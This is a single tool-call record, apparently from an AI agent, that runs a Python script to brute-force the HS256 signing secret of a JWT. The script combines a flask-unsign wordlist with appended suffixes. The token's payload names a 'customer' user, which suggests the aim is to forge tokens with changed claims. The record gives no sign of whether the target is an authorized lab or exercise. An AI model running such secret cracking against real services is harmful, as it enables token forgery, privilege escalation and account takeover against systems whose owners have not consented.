# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport hmac, hashlib, base64\njwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'\nh,p,s = jwt.split('.')\nmsg = f'{h}.{p}'.encode()\nwant = s.encode()\nwl='/home/djx/.local/lib/python3.10/site-packages/flask_unsign_wordlist/wordlists/all.txt'\nmods = ['','1','12','123','1234','12345','123456','2023','2024','2025','2026','!','!!','@','#','$','?','.','-','_jwt','_key','_secret','jwt','key','secret','!!1','1!','2023!','2024!']\nn=0\nfound=None\nfor line in open(wl,'rb'):\n    w=line.rstrip(b'\\n').rstrip(b'\\r')\n    for m in mods:\n        k=w+m.encode()\n        n+=1\n        if base64.urlsafe_b64encode(hmac.new(k,msg,hashlib.sha256).digest()).rstrip(b'=')==want:\n            found=k; break\n    if found: break\nprint('attempts',n,'found',found)\nEOF","timeout":600},"identifier":"jwt_key_punct_brute"}
```

